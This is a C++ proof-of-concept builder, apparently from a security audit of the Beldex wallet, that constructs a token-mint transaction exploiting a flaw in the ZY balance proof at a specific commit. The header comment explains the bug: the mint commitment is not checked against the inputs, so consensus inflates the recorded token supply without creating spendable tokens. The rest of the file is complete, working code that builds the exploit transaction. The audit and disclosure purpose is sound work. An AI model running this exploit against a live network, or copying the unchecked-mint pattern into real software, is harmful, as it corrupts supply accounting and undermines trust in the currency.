// PoC-only builder (private regtest, audit commit 51bdf70).
//
// Defines tools::wallet2::create_token_mint_with_input_tx_poc, declared in
// src/wallet/wallet2.h. This translation unit is compiled ONLY into the
// poc-l2 builder executable (see poc-l2/CMakeLists.txt); it is not part of
// the wallet library, so stock beldex-wallet-cli / beldex-wallet-rpc do
// not contain this code. No consensus/validation code is touched: the tx
// is assembled with the tree's own cryptonote::construct_tx_and_get_tx_key,
// exactly like a stock mint, except that the source list additionally
// contains one ZY input of exactly `amount`.
//
// Why this is the vulnerable shape at 51bdf70: construct_tx builds the
// zy_balance_proof as P = sum(pseudo-in) - sum(out) whenever a ZY input is
// present, and the TDO amount commitment C (= sum of output commitments,
// declared = amount) is NOT joined into that equation for mint (only burn
// subtracts it). With input == outputs == declared, the balance proof
// verifies, the composition proof verifies (outputs sum to C), and
// consensus raises current_supply/total_minted by `amount` while zero new
// spendable tokens are created. The stock wallet never selects token
// inputs for a mint (wallet2.cpp create_transactions_2), which is why this
// custom builder is needed to prove it end-to-end.
#include <algorithm>
#include <set>
#include <stdexcept>
#include <string>
#include <vector>

#include "beldex_economy.h"
#include "cryptonote_basic/cryptonote_format_utils.h"
#include "cryptonote_core/cryptonote_tx_utils.h"
#include "wallet/wallet2.h"
#include "wallet/wallet_errors.h"

namespace tools
{

wallet2::pending_tx wallet2::create_token_mint_with_input_tx_poc(
    const crypto::token_id& token_id,
    uint64_t amount,
    const size_t fake_outs_count,
    uint32_t priority,
    const std::vector<uint8_t>& extra,
    uint32_t subaddr_account)
{
  using namespace cryptonote;

  THROW_WALLET_EXCEPTION_IF(m_multisig, error::wallet_internal_error,
      "PoC builder does not support multisig wallets");
  THROW_WALLET_EXCEPTION_IF(amount < 2, error::wallet_internal_error,
      "PoC builder amount too small for 60/40 split");

  const auto hf_ver = get_hard_fork_version();
  THROW_WALLET_EXCEPTION_IF(!hf_ver, error::wallet_internal_error,
      "Failed to get hard fork version from daemon");
  THROW_WALLET_EXCEPTION_IF(*hf_ver < feature::PRIVACY_TOKENS,
      error::wallet_internal_error,
      "Privacy tokens not active at current hard fork");

  const auto token_fee = tokens::fee_for_operation(
      *hf_ver, token_descriptor_operation_type::mint_token, m_nettype);
  THROW_WALLET_EXCEPTION_IF(!token_fee.enabled, error::wallet_internal_error,
      "Privacy token operations are not enabled at the current hardfork");

  // Total native fee: exact policy burn + generous network-fee slack.
  // validate_token_transaction_fees accepts burned >= burn_amount (mint is
  // not exact_burn) and txnFee >= burned + governance_amount (0 for mint);
  // the network fee itself is < 0.1 BDX at these sizes, so 1 BDX of slack
  // is plenty and keeps the builder free of fee-estimation loops.
  const uint64_t fee_total = token_fee.burn_amount + token_fee.governance_amount
      + beldex::COIN; // +1 BDX network-fee slack

  // ---- select transfers -------------------------------------------------
  // One ZY transfer of exactly `amount` (the input that will be re-spent),
  // plus native BDX transfers covering fee_total. Prefer the largest BDX
  // outputs so the input count (and tx weight) stays small.
  size_t zy_idx = m_transfers.size();
  std::vector<size_t> bdx_candidates;
  for (size_t i = 0; i < m_transfers.size(); ++i)
  {
    const transfer_details& td = m_transfers[i];
    if (is_spent(td, false) || td.m_frozen || td.m_key_image_partial)
      continue;
    if (!is_transfer_unlocked(td))
      continue;
    if (td.m_subaddr_index.major != subaddr_account)
      continue;
    if (td.is_zyphora())
    {
      if (td.get_token_id() == token_id && td.amount() == amount
          && zy_idx == m_transfers.size())
        zy_idx = i;
    }
    else if (td.is_rct())
    {
      bdx_candidates.push_back(i);
    }
  }
  THROW_WALLET_EXCEPTION_IF(zy_idx == m_transfers.size(),
      error::wallet_internal_error,
      "PoC builder: no unlocked ZY transfer of exactly the mint amount found");

  std::sort(bdx_candidates.begin(), bdx_candidates.end(),
      [this](size_t a, size_t b) {
        return m_transfers[a].amount() > m_transfers[b].amount();
      });
  std::vector<size_t> selected;
  selected.push_back(zy_idx);
  uint64_t bdx_in = 0;
  for (size_t i : bdx_candidates)
  {
    if (bdx_in >= fee_total)
      break;
    selected.push_back(i);
    bdx_in += m_transfers[i].amount();
  }
  THROW_WALLET_EXCEPTION_IF(bdx_in < fee_total, error::wallet_internal_error,
      "PoC builder: not enough unlocked BDX for mint fee/burn");

  // ---- decoys ------------------------------------------------------------
  std::vector<std::vector<get_outs_entry>> outs;
  get_outs(outs, selected, fake_outs_count, /*has_rct=*/true);
  THROW_WALLET_EXCEPTION_IF(outs.size() != selected.size(),
      error::wallet_internal_error, "PoC builder: get_outs size mismatch");

  // ---- sources (same preparation as wallet2::transfer_selected_rct) -----
  std::vector<tx_source_entry> sources;
  for (size_t n = 0; n < selected.size(); ++n)
  {
    const transfer_details& td = m_transfers[selected[n]];
    tx_source_entry src;
    src.amount = td.amount();
    src.rct = td.is_rct();
    THROW_WALLET_EXCEPTION_IF(outs[n].size() < fake_outs_count,
        error::wallet_internal_error, "PoC builder: not enough decoys");
    for (size_t k = 0; k < fake_outs_count + 1; ++k)
    {
      tx_source_entry::output_entry oe;
      oe.first = std::get<0>(outs[n][k]);
      oe.second.dest = rct::pk2rct(std::get<1>(outs[n][k]));
      oe.second.mask = std::get<2>(outs[n][k]);
      src.outputs.push_back(oe);
      src.ring_blinded_token_ids.push_back(std::get<3>(outs[n][k]));
    }
    auto it = std::find_if(src.outputs.begin(), src.outputs.end(),
        [&td](const tx_source_entry::output_entry& a) {
          return a.first == td.m_global_output_index;
        });
    THROW_WALLET_EXCEPTION_IF(it == src.outputs.end(),
        error::wallet_internal_error, "PoC builder: real output not in ring");
    tx_source_entry::output_entry real_oe;
    real_oe.first = td.m_global_output_index;
    real_oe.second.dest = rct::pk2rct(td.get_public_key());
    real_oe.second.mask = td.is_zyphora()
        ? rct::pk2rct(var::get<tx_out_zyphora>(
              td.m_tx.vout[td.m_internal_output_index].target).amount_commitment)
        : rct::commit(td.amount(), td.m_mask);
    const size_t real_pos = it - src.outputs.begin();
    *it = real_oe;
    src.ring_blinded_token_ids[real_pos] = td.is_zyphora()
        ? var::get<tx_out_zyphora>(
              td.m_tx.vout[td.m_internal_output_index].target).blinded_token_id
        : crypto::null_tid;
    src.real_out_tx_key = get_tx_pub_key_from_extra(td.m_tx, td.m_pk_index);
    src.real_out_additional_tx_keys = get_additional_tx_pub_keys_from_extra(td.m_tx);
    src.real_output = real_pos;
    src.real_output_in_tx_index = td.m_internal_output_index;
    src.mask = td.m_mask;
    src.token_id = td.m_token_id;
    src.token_mask = td.m_token_mask;
    src.multisig_kLRki = rct::multisig_kLRki({rct::zero(), rct::zero(), rct::zero(), rct::zero()});
    sources.push_back(std::move(src));
  }

  // ---- destinations: ZY 60/40 to self + native change -------------------
  const account_public_address self_addr = m_account.get_keys().m_account_address;
  const uint64_t out1 = amount * 3 / 5;
  const uint64_t out2 = amount - out1;
  std::vector<tx_destination_entry> dsts;
  for (uint64_t a : {out1, out2})
  {
    tx_destination_entry d;
    d.amount = a;
    d.addr = self_addr;
    d.is_subaddress = false;
    d.token_id = token_id;
    dsts.push_back(d);
  }
  tx_destination_entry change_dts;
  change_dts.amount = bdx_in - fee_total;
  change_dts.addr = get_subaddress({subaddr_account, 0});
  change_dts.is_subaddress = subaddr_account != 0;
  change_dts.token_id = crypto::null_tid;
  dsts.push_back(change_dts);

  // ---- construct ---------------------------------------------------------
  beldex_construct_tx_params tx_params = construct_params(
      *hf_ver, txtype::mint_token, priority, token_fee.burn_amount);
  tx_params.governance_fee_fixed = token_fee.governance_amount;
  tx_params.nettype = m_nettype;

  const rct::RCTConfig rct_config{rct::RangeProofType::PaddedBulletproof, 4};

  transaction tx;
  crypto::secret_key tx_key;
  std::vector<crypto::secret_key> additional_tx_keys;
  const bool r = construct_tx_and_get_tx_key(
      m_account.get_keys(), m_subaddresses, sources, dsts, change_dts,
      extra, tx, /*unlock_time=*/0, tx_key, additional_tx_keys,
      rct_config, /*msout=*/nullptr, tx_params);
  THROW_WALLET_EXCEPTION_IF(!r, error::wallet_internal_error,
      "PoC builder: construct_tx_and_get_tx_key failed");

  pending_tx ptx{};
  ptx.tx = tx;
  ptx.fee = fee_total;
  ptx.dust = 0;
  ptx.dust_added_to_fee = false;
  ptx.change_dts = change_dts;
  ptx.selected_transfers = selected;
  ptx.tx_key = tx_key;
  ptx.additional_tx_keys = additional_tx_keys;
  ptx.dests = dsts;
  return ptx;
}

} // namespace tools
